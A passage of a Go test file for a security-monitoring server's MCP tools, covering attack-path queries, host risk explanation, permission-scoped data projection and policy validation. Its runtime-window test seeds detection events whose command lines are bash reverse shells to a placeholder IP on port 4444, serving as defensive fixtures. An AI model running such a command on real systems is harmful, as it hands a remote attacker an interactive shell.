			t.Errorf("severity filter included non-critical dev path: %+v", path)
		}
	}

	result, text, isErr = callTool(t, s, token, "get_attack_paths", map[string]any{"limit": 1})
	if isErr {
		t.Fatalf("get_attack_paths limit error: %s", text)
	}
	if paths := asSlice(t, result["paths"]); len(paths) != 1 {
		t.Errorf("limit paths = %d, want 1", len(paths))
	}
	if result["total_paths"] != float64(2) {
		t.Errorf("limit total_paths = %v, want pre-limit 2", result["total_paths"])
	}

	denied := createKey(t, a, "hosts-reader", models.PermHostsRead)
	_, text, isErr = callTool(t, s, denied, "get_attack_paths", map[string]any{})
	if !isErr || text != "forbidden: missing permission findings:read" {
		t.Errorf("get_attack_paths denied error = %q isError = %v", text, isErr)
	}

	if _, text, isErr = callTool(t, s, token, "get_attack_paths", map[string]any{"tags": map[string]string{"bad key": "v"}}); !isErr {
		t.Errorf("get_attack_paths accepted an invalid tag filter: %s", text)
	}
}

func TestExplainHostRisk(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	risky := seedGraphHost(t, st, "hst_explain_risky", "risky-web", map[string]string{"env": "prod"}, true)
	clean := seedGraphHost(t, st, "hst_explain_clean", "clean-web", nil, false)
	seedGraphCVEFinding(t, st, risky.ID, "fnd_explain_risky", models.SeverityCritical, "CVE-2024-3094")

	token := createKey(t, a, "hosts-findings-reader", models.PermHostsRead, models.PermFindingsRead)

	for _, hostRef := range []string{risky.ID, "RISKY-WEB"} {
		result, text, isErr := callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": hostRef})
		if isErr {
			t.Fatalf("explain_host_risk %q error: %s", hostRef, text)
		}
		if result["host_id"] != risky.ID || result["hostname"] != risky.Hostname {
			t.Errorf("explain_host_risk %q identity = %v/%v", hostRef, result["host_id"], result["hostname"])
		}
		if result["risk_level"] != string(models.SeverityCritical) {
			t.Errorf("explain_host_risk %q risk_level = %v, want critical", hostRef, result["risk_level"])
		}
		if paths := asSlice(t, result["attack_paths"]); len(paths) == 0 {
			t.Errorf("explain_host_risk %q returned no attack paths", hostRef)
		}
		if nodes := asSlice(t, result["nodes"]); len(nodes) == 0 {
			t.Errorf("explain_host_risk %q returned no graph nodes", hostRef)
		}
		if remediation := asSlice(t, result["top_remediation"]); len(remediation) == 0 {
			t.Errorf("explain_host_risk %q returned no remediation", hostRef)
		}
	}

	result, text, isErr := callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": clean.ID})
	if isErr {
		t.Fatalf("explain_host_risk clean error: %s", text)
	}
	if result["risk_level"] != string(models.SeverityInfo) {
		t.Errorf("clean risk_level = %v, want info", result["risk_level"])
	}
	if paths := asSlice(t, result["attack_paths"]); len(paths) != 0 {
		t.Errorf("clean attack_paths = %v, want empty", paths)
	}
	if summary, _ := result["summary"].(string); !strings.Contains(summary, "No cross-layer attack paths") {
		t.Errorf("clean summary = %q", summary)
	}

	if _, text, isErr = callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": "does-not-exist"}); !isErr || !strings.Contains(text, "host not found") {
		t.Errorf("explain_host_risk missing host error = %q isError = %v", text, isErr)
	}
	if _, text, isErr = callTool(t, s, token, "explain_host_risk", map[string]any{}); !isErr || !strings.Contains(text, "host_id is required") {
		t.Errorf("explain_host_risk missing arg error = %q isError = %v", text, isErr)
	}

	denied := createKey(t, a, "findings-reader", models.PermFindingsRead)
	_, text, isErr = callTool(t, s, denied, "explain_host_risk", map[string]any{"host_id": risky.ID})
	if !isErr || text != "forbidden: missing permission hosts:read" {
		t.Errorf("explain_host_risk denied error = %q isError = %v", text, isErr)
	}
	hostsOnly := createKey(t, a, "hosts-only", models.PermHostsRead)
	_, text, isErr = callTool(t, s, hostsOnly, "explain_host_risk", map[string]any{"host_id": risky.ID})
	if !isErr || text != "forbidden: missing permission findings:read" {
		t.Errorf("explain_host_risk hosts-only error = %q isError = %v", text, isErr)
	}
}

func TestExplainHostRiskRuntimeWindow(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })

	s, st, a := newTestServerWithLogStore(t, ls)
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	wid := models.DefaultWorkspaceID

	recent := seedGraphHost(t, st, "hst_runtime_recent", "recent-1", nil, false)
	stale := seedGraphHost(t, st, "hst_runtime_stale", "stale-1", nil, false)

	recentEvent := runtimeDetection(wid, recent.ID, recent.Hostname, "rt_explain_recent", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1", now.Add(-time.Hour))
	staleEvent := runtimeDetection(wid, stale.ID, stale.Hostname, "rt_explain_stale", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.89/4444 0>&1", now.Add(-25*time.Hour))
	if err := ls.Append(ctx, wid, []models.SecurityLogEvent{
		ebpf.EventToLogEvent(recentEvent),
		ebpf.EventToLogEvent(staleEvent),
	}); err != nil {
		t.Fatalf("append runtime events: %v", err)
	}

	token := createKey(t, a, "hosts-runtime-reader", models.PermHostsRead, models.PermFindingsRead, models.PermRuntimeRead)

	result, text, isErr := callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": recent.Hostname})
	if isErr {
		t.Fatalf("explain_host_risk recent error: %s", text)
	}
	paths := asSlice(t, result["attack_paths"])
	if len(paths) != 1 {
		t.Fatalf("recent attack_paths = %d, want 1", len(paths))
	}
	if kind := asMap(t, paths[0])["kind"]; kind != string(models.AttackPathActiveIntrusion) {
		t.Errorf("recent path kind = %v, want %s", kind, models.AttackPathActiveIntrusion)
	}
	if result["risk_level"] != string(models.SeverityCritical) {
		t.Errorf("recent risk_level = %v, want critical", result["risk_level"])
	}

	result, text, isErr = callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": stale.ID})
	if isErr {
		t.Fatalf("explain_host_risk stale error: %s", text)
	}
	if paths := asSlice(t, result["attack_paths"]); len(paths) != 0 {
		t.Errorf("stale attack_paths = %d, want 0 outside the 24h window", len(paths))
	}
}

// countingStore records host-detail data access so tests can assert projections skip queries.
type countingStore struct {
	store.Store
	snapshots int
	findings  int
	drift     int
}

func (c *countingStore) GetLatestSnapshot(ctx context.Context, workspaceID, hostID string) (*models.Snapshot, error) {
	c.snapshots++
	return c.Store.GetLatestSnapshot(ctx, workspaceID, hostID)
}

func (c *countingStore) GetLatestSnapshots(ctx context.Context, workspaceID string, hostIDs []string) (map[string]*models.Snapshot, error) {
	c.snapshots++
	return c.Store.GetLatestSnapshots(ctx, workspaceID, hostIDs)
}

func (c *countingStore) ListHostSnapshots(ctx context.Context, workspaceID, hostID string, limit int) ([]models.Snapshot, error) {
	c.snapshots++
	return c.Store.ListHostSnapshots(ctx, workspaceID, hostID, limit)
}

func (c *countingStore) ListFindings(ctx context.Context, workspaceID string, filter store.FindingFilter) ([]models.Finding, error) {
	c.findings++
	return c.Store.ListFindings(ctx, workspaceID, filter)
}

func (c *countingStore) ListDriftEvents(ctx context.Context, workspaceID, hostID string, limit int) ([]models.DriftEvent, error) {
	c.drift++
	return c.Store.ListDriftEvents(ctx, workspaceID, hostID, limit)
}

func (c *countingStore) ListDriftEventsByHosts(ctx context.Context, workspaceID string, hostIDs []string, limit int) ([]models.DriftEvent, error) {
	c.drift++
	return c.Store.ListDriftEventsByHosts(ctx, workspaceID, hostIDs, limit)
}

func newProjectionTestServer(t *testing.T) (*Server, store.Store, *auth.LocalAdminAuth, *countingStore) {
	t.Helper()
	st := testdb.OpenMemory(t, mcpTestTemplate, sqlite.Open)
	a := auth.NewLocalAdminAuth(st, "test-session-secret", false)
	counting := &countingStore{Store: st}
	s := NewServer(Options{
		Store:   counting,
		Auth:    a,
		BaseURL: "https://vulnfrog.test",
	})
	return s, st, a, counting
}

func seedProjectionHost(t *testing.T, st store.Store) models.Host {
	t.Helper()
	ctx := context.Background()
	workspaceID := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)

	host := models.Host{
		ID:              "hst_proj",
		WorkspaceID:     workspaceID,
		Hostname:        "proj-1",
		Status:          models.HostStatusOnline,
		LastHeartbeatAt: now,
		CreatedAt:       now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed projection host: %v", err)
	}

	snap := models.Snapshot{
		ID:          "snap_proj",
		WorkspaceID: workspaceID,
		HostID:      host.ID,
		CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: host.Hostname, OS: "linux", Distro: "Ubuntu"},
			Ports: []models.ListeningSocket{{
				Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, Process: "sshd", User: "root", Public: true,
			}},
			Firewall:      models.FirewallPosture{Backend: "ufw", Active: true, DefaultInbound: "deny"},
			Compliance:    &models.CompliancePosture{FIPSEnabled: true, MACFramework: "apparmor"},
			FIM:           []models.FIMEntry{{Path: "/etc/passwd", SHA256: "deadbeef", Exists: true}},
			RuntimeSensor: &models.RuntimeSensorStatus{Enabled: true, Active: true, Mode: "detect"},
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("seed projection snapshot: %v", err)
	}

	findings := []models.Finding{
		{
			ID: "fnd_proj_exposure", Fingerprint: "fp-proj-exposure", RuleID: analyzer.RuleExposureSensitive,
			Category: models.CategoryExposure, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "SSH exposed", Description: "SSH is publicly reachable.", Remediation: "Restrict SSH.",
		},
		{
			ID: "fnd_proj_compliance", Fingerprint: "fp-proj-compliance", RuleID: "compliance.auditd",
			Category: models.CategoryCompliance, Severity: models.SeverityMedium, Status: models.FindingStatusOpen,
			Title: "Auditd inactive", Description: "auditd is not running.", Remediation: "Enable auditd.",
		},
		{
			ID: "fnd_proj_fim", Fingerprint: "fp-proj-fim", RuleID: "fim.passwd",
			Category: models.CategoryFIM, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Password file changed", Description: "/etc/passwd changed.", Remediation: "Review the change.",
		},
		{
			ID: "fnd_proj_runtime", Fingerprint: "fp-proj-runtime", RuleID: "runtime.exec",
			Category: models.CategoryRuntime, Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
			Title: "Suspicious process", Description: "Unexpected shell spawned.", Remediation: "Investigate the process.",
		},
	}
	if _, err := st.ReplaceHostFindings(ctx, workspaceID, host.ID, findings, now); err != nil {
		t.Fatalf("seed projection findings: %v", err)
	}
	return host
}

func TestGetHostDetailOmitsUnpermittedData(t *testing.T) {
	t.Parallel()
	s, st, a, counting := newProjectionTestServer(t)
	host, _ := seedHost(t, st)

	assertHostOnly := func(token, label string) {
		t.Helper()
		*counting = countingStore{Store: st}
		result, text, isErr := callTool(t, s, token, "get_host_detail", map[string]any{"host_id": host.ID})
		if isErr {
			t.Fatalf("%s get_host_detail error: %s", label, text)
		}
		if len(result) != 1 {
			t.Errorf("%s result keys = %v, want only host", label, result)
		}
		if got := asMap(t, result["host"])["id"]; got != host.ID {
			t.Errorf("%s host id = %v, want %s", label, got, host.ID)
		}
		for _, key := range []string{"latest_snapshot", "previous_snapshot", "findings", "attack_surface", "drift"} {
			if _, ok := result[key]; ok {
				t.Errorf("%s result leaked %q", label, key)
			}
		}
		if counting.snapshots != 0 || counting.findings != 0 || counting.drift != 0 {
			t.Errorf("%s queried snapshots=%d findings=%d drift=%d, want 0", label, counting.snapshots, counting.findings, counting.drift)
		}
	}

	assertHostOnly(createKey(t, a, "hosts-reader", models.PermHostsRead), "hosts:read key")

	createWorkspaceUser(t, st, "usr_projector", models.DefaultWorkspaceID, "projector@example.com", models.SystemRoleViewer)
	addWorkspaceMember(t, st, models.DefaultWorkspaceID, "usr_projector", models.SystemRoleViewer)
	downscoped := createOAuthToken(t, st, a, "usr_projector", models.DefaultWorkspaceID, []string{models.PermHostsRead})
	assertHostOnly(downscoped, "downscoped oauth")

	*counting = countingStore{Store: st}
	driftRes, driftText, driftErr := callTool(t, s, downscoped, "get_host_drift", map[string]any{"host_id": host.ID})
	if driftErr {
		t.Fatalf("get_host_drift error: %s", driftText)
	}
	if len(asSlice(t, driftRes["drift"])) != 0 {
		t.Errorf("get_host_drift leaked events to hosts:read token: %v", driftRes)
	}
	surfRes, surfText, surfErr := callTool(t, s, downscoped, "get_attack_surface", map[string]any{"host_id": host.ID})
	if surfErr {
		t.Fatalf("get_attack_surface error: %s", surfText)
	}
	if len(asSlice(t, surfRes["entries"])) != 0 {
		t.Errorf("get_attack_surface leaked entries to hosts:read token: %v", surfRes)
	}
	if counting.snapshots != 0 || counting.findings != 0 || counting.drift != 0 {
		t.Errorf("sibling tools queried snapshots=%d findings=%d drift=%d, want 0", counting.snapshots, counting.findings, counting.drift)
	}
}

func TestGetHostDetailProjectsSnapshotAndGeneralFindings(t *testing.T) {
	t.Parallel()
	s, st, a, _ := newProjectionTestServer(t)
	host := seedProjectionHost(t, st)

	token := createKey(t, a, "hosts-findings", models.PermHostsRead, models.PermFindingsRead)
	result, text, isErr := callTool(t, s, token, "get_host_detail", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_host_detail error: %s", text)
	}
	for _, key := range []string{"host", "latest_snapshot", "previous_snapshot", "findings", "attack_surface", "drift"} {
		if _, ok := result[key]; !ok {
			t.Errorf("result missing %q", key)
		}
	}

	facts := asMap(t, asMap(t, result["latest_snapshot"])["facts"])
	for _, hidden := range []string{"compliance", "fim", "runtime_sensor"} {
		if _, ok := facts[hidden]; ok {
			t.Errorf("latest_snapshot leaked %q facts", hidden)
		}
	}
	if _, ok := facts["ports"]; !ok {
		t.Error("latest_snapshot is missing ports facts")
	}

	findings := asSlice(t, result["findings"])
	if len(findings) != 1 || asMap(t, findings[0])["category"] != string(models.CategoryExposure) {
		t.Errorf("findings = %v, want only the exposure finding", findings)
	}
}

func TestGetHostDetailFullViewerReturnsAllCategories(t *testing.T) {
	t.Parallel()
	s, st, a, _ := newProjectionTestServer(t)
	host := seedProjectionHost(t, st)

	token := createKey(t, a, "viewer", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "get_host_detail", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_host_detail error: %s", text)
	}
	for _, key := range []string{"host", "latest_snapshot", "previous_snapshot", "findings", "attack_surface", "drift"} {
		if _, ok := result[key]; !ok {
			t.Errorf("result missing %q", key)
		}
	}

	facts := asMap(t, asMap(t, result["latest_snapshot"])["facts"])
	for _, want := range []string{"compliance", "fim", "runtime_sensor"} {
		if _, ok := facts[want]; !ok {
			t.Errorf("latest_snapshot missing %q facts", want)
		}
	}

	got := map[string]bool{}
	for _, raw := range asSlice(t, result["findings"]) {
		got[asMap(t, raw)["category"].(string)] = true
	}
	for _, want := range []string{
		string(models.CategoryExposure),
		string(models.CategoryCompliance),
		string(models.CategoryFIM),
		string(models.CategoryRuntime),
	} {
		if !got[want] {
			t.Errorf("findings missing category %q, got %v", want, got)
		}
	}
}

func TestUpsertRejectsShortHMACSecrets(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	writer := createKey(t, a, "alerts-writer", models.PermAlertsWrite)
	strong := strings.Repeat("a", 16)

	_, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"name": "Short webhook", "type": "webhook", "enabled": true,
		"config": map[string]string{"url": "https://example.com/hook", "secret": "short"},
	})
	if !isErr || !strings.Contains(text, "at least 16 bytes") {
		t.Errorf("short alert secret error = %q, isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"name": "Strong webhook", "type": "webhook", "enabled": true,
		"config": map[string]string{"url": "https://example.com/hook", "secret": strong},
	}); isErr {
		t.Errorf("strong alert secret error: %s", text)
	}

	_, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name": "Short wakeup", "target_type": "agent_webhook",
		"config": map[string]string{"url": "https://hooks.example.com/wake", "secret": "short"},
	})
	if !isErr || !strings.Contains(text, "at least 16 bytes") {
		t.Errorf("short wakeup secret error = %q, isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name": "Strong wakeup", "target_type": "agent_webhook",
		"config": map[string]string{"url": "https://hooks.example.com/wake", "secret": strong},
	}); isErr {
		t.Errorf("strong wakeup secret error: %s", text)
	}
}

func TestMCPLogSearchCompletenessMetadataAndInvalidCursor(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("NewParquetStore: %v", err)
	}
	s, _, a := newTestServerWithLogStore(t, ls)
	token := createKey(t, a, "logs-reader", models.AllPermissions()...)

	// Guard exact 38-tool MCP contract.
	listReq := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader([]byte(`{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)))
	listReq.Header.Set("Authorization", "Bearer "+token)
	listRec := httptest.NewRecorder()
	s.ServeHTTP(listRec, listReq)
	if listRec.Code != http.StatusOK {
		t.Fatalf("tools/list status = %d", listRec.Code)
	}
	var listResp struct {
		Result struct {
			Tools []map[string]any `json:"tools"`
		} `json:"result"`
	}
	if err := json.Unmarshal(listRec.Body.Bytes(), &listResp); err != nil {
		t.Fatalf("decode tools/list: %v", err)
	}
	if len(listResp.Result.Tools) != 38 {
		t.Fatalf("MCP tool count = %d, want 38", len(listResp.Result.Tools))
	}

	ts := time.Date(2025, 4, 1, 10, 0, 0, 0, time.UTC)
	if err := ls.Append(context.Background(), models.DefaultWorkspaceID, []models.SecurityLogEvent{
		{ID: "ml3", HostID: "h1", Timestamp: ts.Add(2 * time.Minute), Source: "sshd", Message: "three"},
		{ID: "ml2", HostID: "h1", Timestamp: ts.Add(time.Minute), Source: "sshd", Message: "two"},
		{ID: "ml1", HostID: "h1", Timestamp: ts, Source: "sshd", Message: "one"},
	}); err != nil {
		t.Fatalf("Append logs: %v", err)
	}

	res, text, isErr := callTool(t, s, token, "query_security_logs", map[string]any{"limit": 2})
	if isErr {
		t.Fatalf("query_security_logs error: %s", text)
	}
	if res["returned_count"] != float64(2) || res["matched_count"] != float64(3) || res["truncated"] != true {
		t.Fatalf("page 1 metadata = %+v", res)
	}
	cursor, _ := res["next_cursor"].(string)
	if cursor == "" {
		t.Fatalf("page 1 missing next_cursor: %+v", res)
	}

	res2, text, isErr := callTool(t, s, token, "query_security_logs", map[string]any{"limit": 2, "cursor": cursor})
	if isErr {
		t.Fatalf("query_security_logs page 2 error: %s", text)
	}
	if res2["returned_count"] != float64(1) || res2["truncated"] != false {
		t.Fatalf("page 2 metadata = %+v", res2)
	}

	_, text, isErr = callTool(t, s, token, "query_security_logs", map[string]any{"cursor": "%%%bad%%%"})
	if !isErr || text != "invalid cursor" {
		t.Fatalf("invalid cursor result = (%q, %v), want ('invalid cursor', true)", text, isErr)
	}
}

func TestUpdatePolicyRejectsUnsafeTriagePromptPlaceholders(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "policy-writer", auth.ScopeRead, auth.ScopeWrite)

	for _, tmpl := range []string{
		"Investigate {{host}}",
		"Investigate {{title}}",
		"Investigate {{mcp_token}}",
	} {
		_, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
			"default_triage_prompt": tmpl,
		})
		if !isErr {
			t.Fatalf("update_policy accepted unsafe prompt %q", tmpl)
		}
		if !strings.Contains(text, "invalid default_triage_prompt") || !strings.Contains(text, "untrusted placeholder") {
			t.Fatalf("update_policy unsafe prompt %q error = %q", tmpl, text)
		}
	}

	safe := "Case {{case_id}} ({{severity}}) {{event}} at {{resource_uri}} ws={{workspace_id}} mcp={{mcp_resource}}"
	result, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
		"default_triage_prompt": safe,
	})
	if isErr {
		t.Fatalf("update_policy rejected safe prompt: %s", text)
	}
	if got := asMap(t, result["policy"])["default_triage_prompt"]; got != safe {
		t.Fatalf("default_triage_prompt = %v, want %q", got, safe)
	}
}

func TestPolicyOptionsRoundTripValidationAndClearing(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	token := createKey(t, a, "policy-writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
		"enforce_min_alert_severity":     true,
		"storm":                          map[string]any{"window_seconds": 120, "threshold": 5, "pause_seconds": 600},
		"notification_max_attempts":      3,
		"notification_retry_seconds":     15,
		"verification_freshness_minutes": 10,
		"scan_gate":                      map[string]any{"fail_on": "critical", "fail_on_kev": true, "fail_on_unknown": false},
		"sla_days":                       map[string]any{"kev": 7, "critical": 14, "high": 21, "medium": 45, "low": 90, "due_soon": 5},
		"additional_sensitive_ports":     []int{3389, 22, 3389, 8080},
		"ssh_failed_threshold":           20,
		"ssh_quiet_hours":                12,
		"require_suppression_reason":     true,
		"max_suppression_hours":          48,
		"runtime_allowlist":              []string{" /usr/bin/curl ", "/usr/bin/curl", "/opt/agent"},
	})
	if isErr {
		t.Fatalf("update_policy options error: %s", text)
	}
	policy := asMap(t, result["policy"])
	if policy["enforce_min_alert_severity"] != true || policy["require_suppression_reason"] != true {
		t.Errorf("policy booleans = %+v", policy)
	}
	storm := asMap(t, policy["storm"])
	if storm["window_seconds"] != float64(120) || storm["threshold"] != float64(5) || storm["pause_seconds"] != float64(600) {
		t.Errorf("storm = %+v", storm)
	}
	scanGate := asMap(t, policy["scan_gate"])
	if scanGate["fail_on"] != "critical" || scanGate["fail_on_kev"] != true || scanGate["fail_on_unknown"] != false {
		t.Errorf("scan_gate = %+v", scanGate)
	}
	sla := asMap(t, policy["sla_days"])
	for key, want := range map[string]float64{"kev": 7, "critical": 14, "high": 21, "medium": 45, "low": 90, "due_soon": 5} {
		if sla[key] != want {
			t.Errorf("sla_days[%s] = %v, want %v", key, sla[key], want)
		}
	}

	stored, err := st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("GetPolicy: %v", err)
	}
	if !stored.EnforceMinAlertSeverity || !stored.RequireSuppressionReason {
		t.Errorf("stored booleans = %+v", stored.PolicyOptions)
	}
	if stored.Storm == nil || *stored.Storm != (models.StormPolicy{WindowSeconds: 120, Threshold: 5, PauseSeconds: 600}) {
		t.Errorf("stored storm = %+v", stored.Storm)
	}
	if stored.ScanGate == nil || stored.ScanGate.FailOn != models.SeverityCritical || !stored.ScanGate.FailOnKEV || stored.ScanGate.FailOnUnknown {
		t.Errorf("stored scan gate = %+v", stored.ScanGate)
	}
	if stored.SLADays == nil || *stored.SLADays != (models.SLAPolicy{KEV: 7, Critical: 14, High: 21, Medium: 45, Low: 90, DueSoon: 5}) {
		t.Errorf("stored sla = %+v", stored.SLADays)
	}
	if len(stored.AdditionalSensitivePorts) != 3 || stored.AdditionalSensitivePorts[0] != 22 || stored.AdditionalSensitivePorts[1] != 3389 || stored.AdditionalSensitivePorts[2] != 8080 {
		t.Errorf("stored sensitive ports = %v", stored.AdditionalSensitivePorts)
	}
	if stored.SSHFailedThreshold == nil || *stored.SSHFailedThreshold != 20 || stored.SSHQuietHours == nil || *stored.SSHQuietHours != 12 {
		t.Errorf("stored ssh thresholds = %+v", stored.PolicyOptions)
	}
	if stored.NotificationMaxAttempts == nil || *stored.NotificationMaxAttempts != 3 ||
		stored.NotificationRetrySeconds == nil || *stored.NotificationRetrySeconds != 15 ||
		stored.VerificationFreshnessMinutes == nil || *stored.VerificationFreshnessMinutes != 10 ||
		stored.MaxSuppressionHours == nil || *stored.MaxSuppressionHours != 48 {
		t.Errorf("stored notification options = %+v", stored.PolicyOptions)
	}
	if len(stored.RuntimeAllowlist) != 2 || stored.RuntimeAllowlist[0] != "/usr/bin/curl" || stored.RuntimeAllowlist[1] != "/opt/agent" {
		t.Errorf("stored runtime allowlist = %v", stored.RuntimeAllowlist)
	}

	result, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"storm":    map[string]any{"threshold": 7},
		"sla_days": map[string]any{"high": 25},
	})
	if isErr {
		t.Fatalf("partial options update error: %s", text)
	}
	stored, _ = st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if stored.Storm == nil || stored.Storm.WindowSeconds != 120 || stored.Storm.Threshold != 7 || stored.Storm.PauseSeconds != 600 {
		t.Errorf("partial storm merge = %+v", stored.Storm)
	}
	if stored.SLADays == nil || stored.SLADays.KEV != 7 || stored.SLADays.High != 25 || stored.SLADays.DueSoon != 5 {
		t.Errorf("partial sla merge = %+v", stored.SLADays)
	}

	full, fullText, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{})
	if isErr {
		t.Fatalf("full compliance summary error: %s", fullText)
	}
	fullSchedule := asMap(t, full["sla_schedule"])
	if full["custom_slas"] != true || fullSchedule["kev"] != float64(7) || fullSchedule["high"] != float64(25) {
		t.Errorf("full summary sla fields = %+v", full)
	}
	compact, compactText, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{"compact": true})
	if isErr {
		t.Fatalf("compact compliance summary error: %s", compactText)
	}
	compactSchedule := asMap(t, compact["sla_schedule"])
	if compact["custom_slas"] != true || compactSchedule["critical"] != float64(14) || compactSchedule["due_soon"] != float64(5) {
		t.Errorf("compact summary sla fields = %+v", compact)
	}

	for name, args := range map[string]map[string]any{
		"runtime allowlist":     {"runtime_allowlist": []string{"/etc/*"}},
		"storm range":           {"storm": map[string]any{"threshold": 1}},
		"scan gate severity":    {"scan_gate": map[string]any{"fail_on": "info"}},
		"sla range":             {"sla_days": map[string]any{"kev": 0}},
		"sensitive port":        {"additional_sensitive_ports": []int{70000}},
		"ssh failed threshold":  {"ssh_failed_threshold": 0},
		"ssh quiet hours":       {"ssh_quiet_hours": 200},
		"max suppression hours": {"max_suppression_hours": 9000},
		"notification attempts": {"notification_max_attempts": 11},
	} {
		if _, text, isErr := callTool(t, s, token, "update_policy", args); !isErr {
			t.Errorf("update_policy %s accepted invalid value: %s", name, text)
		}
	}
	stored, _ = st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if stored.SLADays == nil || stored.SLADays.High != 25 {
		t.Errorf("invalid updates changed stored policy: %+v", stored.PolicyOptions)
	}

	if _, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"additional_sensitive_ports": []int{443},
	}); isErr {
		t.Fatalf("set sensitive ports error: %s", text)
	}
	if _, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"additional_sensitive_ports": []int{},
	}); isErr {
		t.Fatalf("clear sensitive ports error: %s", text)
	}
	stored, _ = st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if len(stored.AdditionalSensitivePorts) != 0 {
		t.Errorf("empty additional_sensitive_ports did not clear: %v", stored.AdditionalSensitivePorts)
	}

	if _, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"enforce_min_alert_severity":     false,
		"storm":                          nil,
		"notification_max_attempts":      nil,
		"notification_retry_seconds":     nil,
		"verification_freshness_minutes": nil,
		"scan_gate":                      nil,
		"sla_days":                       nil,
		"additional_sensitive_ports":     nil,
		"ssh_failed_threshold":           nil,
		"ssh_quiet_hours":                nil,
		"require_suppression_reason":     false,
		"max_suppression_hours":          nil,
	}); isErr {
		t.Fatalf("clear policy options error: %s", text)
	}
	stored, _ = st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if stored.Storm != nil || stored.ScanGate != nil || stored.SLADays != nil ||
		stored.NotificationMaxAttempts != nil || stored.NotificationRetrySeconds != nil ||
		stored.VerificationFreshnessMinutes != nil || stored.SSHFailedThreshold != nil ||
		stored.SSHQuietHours != nil || stored.MaxSuppressionHours != nil {
		t.Errorf("policy options not cleared: %+v", stored.PolicyOptions)
	}
	result, text, isErr = callTool(t, s, token, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("get_policy after clear error: %s", text)
	}
	cleared := asMap(t, result["policy"])
	if _, ok := cleared["storm"]; ok {
		t.Errorf("cleared policy still has storm: %+v", cleared["storm"])
	}
	if ports, ok := cleared["additional_sensitive_ports"]; ok && len(asSlice(t, ports)) != 0 {
		t.Errorf("cleared policy ports = %+v", ports)
	}
	full, _, _ = callTool(t, s, token, "get_compliance_summary", map[string]any{})
	if full["custom_slas"] != false {
		t.Errorf("custom_slas after clear = %v, want false", full["custom_slas"])
	}
}

type policyReconcileCountingStore struct {
	store.Store
	legacyListHosts    int
	legacyGetLatest    int
	legacyListFindings int
	listHostsPage      int
	bulkLatest         int
}

func (c *policyReconcileCountingStore) ListHosts(ctx context.Context, workspaceID string) ([]models.Host, error) {
	c.legacyListHosts++
	return c.Store.ListHosts(ctx, workspaceID)
}

func (c *policyReconcileCountingStore) ListHostsPage(ctx context.Context, workspaceID, afterHostID string, limit int) ([]models.Host, error) {
	c.listHostsPage++
	return c.Store.ListHostsPage(ctx, workspaceID, afterHostID, limit)
}

func (c *policyReconcileCountingStore) GetLatestSnapshot(ctx context.Context, workspaceID, hostID string) (*models.Snapshot, error) {
	c.legacyGetLatest++
	return c.Store.GetLatestSnapshot(ctx, workspaceID, hostID)
}

func (c *policyReconcileCountingStore) GetLatestSnapshots(ctx context.Context, workspaceID string, hostIDs []string) (map[string]*models.Snapshot, error) {
	c.bulkLatest++
	return c.Store.GetLatestSnapshots(ctx, workspaceID, hostIDs)
}

func (c *policyReconcileCountingStore) ListFindings(ctx context.Context, workspaceID string, filter store.FindingFilter) ([]models.Finding, error) {
	c.legacyListFindings++
	return c.Store.ListFindings(ctx, workspaceID, filter)
}

func TestUpdatePolicyReconcileUsesPagedService(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)
	for i := 0; i < 2; i++ {
